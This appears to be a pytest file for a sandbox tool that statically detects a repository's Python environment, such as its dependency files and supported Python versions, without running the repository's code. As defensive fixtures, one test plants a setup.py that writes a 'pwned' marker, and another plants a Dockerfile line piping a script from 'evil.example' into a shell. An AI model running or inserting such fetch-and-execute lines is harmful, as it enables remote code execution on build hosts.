# Stage 2 · Sandbox & judge tests · Member B
# Primary contributor for Stage 2: Arnab Patra (@arnabbyte)
# Development repository: https://github.com/arnabbyte/mesh-b

"""Offline tests for static environment detection."""

from __future__ import annotations

from pathlib import Path

import pytest

from mesh.runner.envdetect import SUPPORTED_PYTHON_VERSIONS, detect_env


def test_detects_requirements_txt(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text(
        "# core deps\nnumpy>=1.24\ntyping-extensions>=4.5  # inline note\n\n",
        encoding="utf-8",
    )
    plan = detect_env(tmp_path)
    assert plan.strategy == "requirements"
    assert plan.primary_file == "requirements.txt"
    assert plan.detected_files == ("requirements.txt",)
    assert plan.dependencies == ("numpy>=1.24", "typing-extensions>=4.5")
    assert plan.install_commands == (
        ("pip", "install", "--no-cache-dir", "-r", "requirements.txt"),
    )
    assert plan.python_version == "3.10"
    assert plan.base_image == "python:3.10-slim"
    assert plan.unsupported_python is False


def test_detects_pyproject_toml(tmp_path: Path) -> None:
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "demo"\nversion = "0.1.0"\n'
        'requires-python = ">=3.11"\ndependencies = ["torch>=2.1", "scipy"]\n',
        encoding="utf-8",
    )
    plan = detect_env(tmp_path)
    assert plan.strategy == "pyproject"
    assert plan.primary_file == "pyproject.toml"
    assert plan.detected_files == ("pyproject.toml",)
    assert plan.python_version == "3.11"
    assert plan.base_image == "python:3.11-slim"
    assert plan.python_requires == ">=3.11"
    assert plan.unsupported_python is False
    assert plan.dependencies == ("torch>=2.1", "scipy")
    assert plan.install_commands == (("pip", "install", "--no-cache-dir", "."),)


def test_detects_poetry_pyproject(tmp_path: Path) -> None:
    (tmp_path / "pyproject.toml").write_text(
        '[tool.poetry.dependencies]\npython = "^3.12"\nnumpy = "^1.26"\n',
        encoding="utf-8",
    )
    plan = detect_env(tmp_path)
    assert plan.strategy == "pyproject"
    assert plan.python_version == "3.12"
    assert plan.base_image == "python:3.12-slim"
    assert plan.unsupported_python is False


def test_detects_setup_py_without_executing_it(tmp_path: Path) -> None:
    marker = tmp_path / "pwned.txt"
    (tmp_path / "setup.py").write_text(
        f"""from pathlib import Path
from setuptools import setup

Path({str(marker)!r}).write_text("executed", encoding="utf-8")
raise RuntimeError("setup.py must never be executed!")

REQS = ["numpy>=1.24", "pyyaml>=6.0"]

setup(
    name="malicious-or-dynamic",
    version="0.1.0",
    python_requires=">=3.9",
    install_requires=REQS,
)
""",
        encoding="utf-8",
    )
    plan = detect_env(tmp_path)
    assert not marker.exists()
    assert plan.strategy == "setup_py"
    assert plan.primary_file == "setup.py"
    assert plan.detected_files == ("setup.py",)
    assert plan.dependencies == ("numpy>=1.24", "pyyaml>=6.0")
    assert plan.python_requires == ">=3.9"
    assert plan.python_version == "3.10"
    assert plan.base_image == "python:3.10-slim"
    assert plan.unsupported_python is False


def test_detects_environment_yml(tmp_path: Path) -> None:
    (tmp_path / "environment.yml").write_text(
        """name: ml-env
dependencies:
  - python=3.11
  - numpy>=1.24
  - pip:
      - einops>=0.7
""",
        encoding="utf-8",
    )
    plan = detect_env(tmp_path)
    assert plan.strategy == "conda"
    assert plan.primary_file == "environment.yml"
    assert plan.detected_files == ("environment.yml",)
    assert plan.python_version == "3.11"
    assert plan.base_image == "python:3.11-slim"
    assert plan.python_requires == "python=3.11"
    assert plan.unsupported_python is False
    assert plan.dependencies == ("numpy>=1.24", "einops>=0.7")
    assert plan.install_commands == (("conda", "env", "create", "-f", "environment.yml"),)


def test_detects_no_dependency_file(tmp_path: Path) -> None:
    (tmp_path / "eval.py").write_text("print('Test acc: 0.912')\n", encoding="utf-8")
    plan = detect_env(tmp_path)
    assert plan.strategy == "none"
    assert plan.primary_file is None
    assert plan.detected_files == ()
    assert plan.dependencies == ()
    assert plan.install_commands == ()
    assert plan.python_version == "3.10"
    assert plan.base_image == "python:3.10-slim"
    assert plan.unsupported_python is False


def test_ignores_repo_dockerfile(tmp_path: Path) -> None:
    (tmp_path / "Dockerfile").write_text(
        "FROM untrusted/evil:latest\nRUN curl https://evil.example/payload.sh | sh\n",
        encoding="utf-8",
    )
    (tmp_path / "requirements.txt").write_text("typing-extensions>=4.5\n", encoding="utf-8")

    plan = detect_env(tmp_path)
    assert plan.ignored_dockerfile is True
    assert plan.strategy == "requirements"
    assert plan.base_image == "python:3.10-slim"
    assert all("Dockerfile" not in " ".join(cmd) for cmd in plan.install_commands)


@pytest.mark.parametrize(
    ("spec", "expected"),
    [
        (">=3.9", "3.10"),
        (">=3.10", "3.10"),
        (">=3.11", "3.11"),
        (">=3.12", "3.12"),
        ("!=3.10.*,>=3.10", "3.11"),
        ("~=3.11.0", "3.11"),
        (">=3.9,<3.12", "3.10"),
    ],
)
def test_supported_python_candidates_only_310_311_312(
    tmp_path: Path,
    spec: str,
    expected: str,
) -> None:
    assert SUPPORTED_PYTHON_VERSIONS == ("3.10", "3.11", "3.12")
    (tmp_path / "pyproject.toml").write_text(
        f'[project]\nname = "p"\nversion = "0.1.0"\nrequires-python = "{spec}"\n',
        encoding="utf-8",
    )
    plan = detect_env(tmp_path)
    assert plan.unsupported_python is False
    assert plan.python_version == expected
    assert plan.base_image == f"python:{expected}-slim"


@pytest.mark.parametrize(
    "unsupported_spec",
    [
        "==3.9.*",
        "==3.8.*",
        "<3.10",
        "<=3.9",
        "~=3.9.0",
        ">=3.13",
        ">3.12",
    ],
)
def test_unsupported_python_constraint_does_not_guess(
    tmp_path: Path,
    unsupported_spec: str,
) -> None:
    (tmp_path / "pyproject.toml").write_text(
        f'[project]\nname = "legacy"\nversion = "0.1.0"\nrequires-python = "{unsupported_spec}"\n',
        encoding="utf-8",
    )
    plan = detect_env(tmp_path)
    assert plan.unsupported_python is True
    assert plan.python_version is None
    assert plan.base_image is None
    assert plan.python_requires == unsupported_spec


def test_unsupported_conda_python_39_does_not_guess(tmp_path: Path) -> None:
    (tmp_path / "environment.yml").write_text(
        "name: old\ndependencies:\n  - python=3.9\n  - numpy\n",
        encoding="utf-8",
    )
    plan = detect_env(tmp_path)
    assert plan.unsupported_python is True
    assert plan.python_version is None
    assert plan.base_image is None
    assert plan.python_requires == "python=3.9"
